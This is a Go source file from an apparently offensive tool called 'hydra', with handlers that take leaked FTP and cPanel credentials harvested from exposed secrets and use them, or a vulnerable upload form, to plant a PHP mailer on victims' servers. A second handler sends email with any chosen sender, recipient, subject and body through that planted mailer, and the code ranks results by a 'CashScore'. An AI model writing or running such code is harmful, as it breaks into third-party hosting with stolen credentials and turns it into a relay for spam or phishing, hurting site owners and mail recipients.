package api

import (
	"log"
	"net/http"
	"net/url"
	"strconv"
	"strings"

	"github.com/go-chi/chi/v5"

	"hydra/internal/mailer"
	"hydra/internal/score"
	"hydra/internal/store"
)

// handleHitMailer dépose un mailer sur l'hôte de la preuve, via les identifiants
// FTP présents dans la même exposition.
func (s *Server) handleHitMailer(w http.ResponseWriter, r *http.Request) {
	proprietaire := ownerID(currentUser(r.Context()))
	id, err := strconv.ParseInt(chi.URLParam(r, "id"), 10, 64)
	if err != nil {
		writeError(w, http.StatusBadRequest, errInvalidID.Error())
		return
	}
	hit, err := s.store.HitByID(r.Context(), id, proprietaire)
	if err != nil {
		writeError(w, http.StatusNotFound, "preuve introuvable")
		return
	}
	freres, err := s.store.Hits(r.Context(), proprietaire, "", "", hit.Host, 500)
	if err != nil {
		writeError(w, http.StatusInternalServerError, cleanMessage(err))
		return
	}
	var hote, utilisateur, secret, hoteCpanel, utilisateurCpanel, secretCpanel string
	for _, frere := range freres {
		if frere.CrackID != hit.CrackID {
			continue
		}
		nom, _, _ := strings.Cut(frere.SecretRedacted, "=")
		valeur, err := s.store.Decrypt(frere.SecretEnc)
		if err != nil || valeur == "" {
			continue
		}
		switch {
		case strings.HasPrefix(nom, "FTP_HOST"), strings.HasPrefix(nom, "FTP_SERVER"):
			hote = valeur
		case strings.HasPrefix(nom, "FTP_USER"), strings.HasPrefix(nom, "FTP_LOGIN"):
			utilisateur = valeur
		case strings.HasPrefix(nom, "FTP_PASS"):
			secret = valeur
		case strings.HasPrefix(nom, "CPANEL_HOST"), strings.HasPrefix(nom, "CPANEL_SERVER"):
			hoteCpanel = valeur
		case strings.HasPrefix(nom, "CPANEL_USER"), strings.HasPrefix(nom, "CPANEL_LOGIN"):
			utilisateurCpanel = valeur
		case strings.HasPrefix(nom, "CPANEL_PASS"):
			secretCpanel = valeur
		}
	}
	preuves := mailer.Preuves{Hote: hote, Utilisateur: utilisateur, Secret: secret}
	preuvesCpanel := mailer.Preuves{Hote: hoteCpanel, Utilisateur: utilisateurCpanel, Secret: secretCpanel}
	ancien := ""
	if hit.Vuln == "mailer-php" && hit.Path != "" {
		ancien = hit.Path
	}
	log.Printf("mailer: depot vers %s", hit.Host)
	vecteur, page := hit.Method, ""
	if valeur, reste, ok := strings.Cut(hit.Method, ":"); ok {
		vecteur, page = valeur, reste
	}
	if vecteur == "" {
		switch {
		case hote != "" && utilisateur != "" && secret != "":
			vecteur = "ftp"
		case hoteCpanel != "" && utilisateurCpanel != "" && secretCpanel != "":
			vecteur = "cpanel"
		case hit.Path != "":
			vecteur = "formulaire"
		}
	}
	if vecteur == "formulaire" && page == "" {
		page = hit.Path
	}
	var lien string
	switch vecteur {
	case "ftp":
		lien, err = mailer.Deployer(r.Context(), hit.Host, preuves)
	case "cpanel":
		lien, err = mailer.DeployerCPanel(r.Context(), hit.Host, preuvesCpanel)
	case "formulaire":
		lien, err = mailer.DeployerFormulaire(r.Context(), hit.Host, page)
	default:
		writeError(w, http.StatusConflict, "aucun vecteur disponible dans cette exposition")
		return
	}
	methode := vecteur
	if vecteur == "formulaire" {
		methode = "formulaire:" + page
	}
	if err != nil {
		writeError(w, http.StatusBadGateway, cleanMessage(err))
		return
	}
	log.Printf("mailer: depot rendu %s", lien)
	analyse, _ := url.Parse(lien)
	log.Printf("mailer: upsert")
	rating := score.Score("mailer-php", "php-mailer", 1)
	preuve, err := s.store.UpsertHit(r.Context(), store.Hit{CrackID: hit.CrackID, UserID: hit.UserID, Host: hit.Host, Path: analyse.Path,
		Vuln: "mailer-php", Service: "php-mailer", SecretRedacted: lien,
		SecretHash: s.store.Fingerprint("mailer\x00" + hit.Host), Status: "valid",
		Points: rating.Points, CashScore: rating.Priority, Method: methode})
	if err != nil {
		writeError(w, http.StatusInternalServerError, cleanMessage(err))
		return
	}
	log.Printf("mailer: upsert rendu %d", preuve.ID)
	if ancien != "" && ancien != analyse.Path {
		mailer.Supprimer(preuves, ancien)
		mailer.SupprimerCPanel(preuvesCpanel, ancien)
		if vecteur == "formulaire" {
			mailer.SupprimerFormulaire(hit.SecretRedacted)
		}
	}
	writeJSON(w, http.StatusCreated, map[string]any{"hit": preuve, "lien": lien})
}

// handleHitMailerEnvoyer déclenche un envoi via le mailer déployé du hit.
func (s *Server) handleHitMailerEnvoyer(w http.ResponseWriter, r *http.Request) {
	proprietaire := ownerID(currentUser(r.Context()))
	id, err := pathID(r)
	if err != nil {
		writeError(w, http.StatusBadRequest, errInvalidID.Error())
		return
	}
	hit, err := s.store.HitByID(r.Context(), id, proprietaire)
	if err != nil {
		writeError(w, http.StatusNotFound, "preuve introuvable")
		return
	}
	if hit.Vuln != "mailer-php" {
		writeError(w, http.StatusConflict, "cette preuve n'est pas un mailer")
		return
	}
	var entree struct {
		De    string `json:"de"`
		Vers  string `json:"vers"`
		Sujet string `json:"sujet"`
		Corps string `json:"corps"`
	}
	if !decodeJSON(w, r, &entree) {
		return
	}
	entree.De = strings.TrimSpace(entree.De)
	entree.Vers = strings.TrimSpace(entree.Vers)
	if entree.De == "" || entree.Vers == "" {
		writeError(w, http.StatusBadRequest, "expéditeur et destinataire requis")
		return
	}
	if entree.Sujet == "" {
		entree.Sujet = "test hydra"
	}
	if entree.Corps == "" {
		entree.Corps = "message de test hydra"
	}
	releve, err := mailer.Envoyer(r.Context(), hit.SecretRedacted, entree.De, entree.Vers, entree.Sujet, entree.Corps)
	if err != nil {
		writeError(w, http.StatusBadGateway, cleanMessage(err))
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"resultat": releve, "vers": entree.Vers})
}
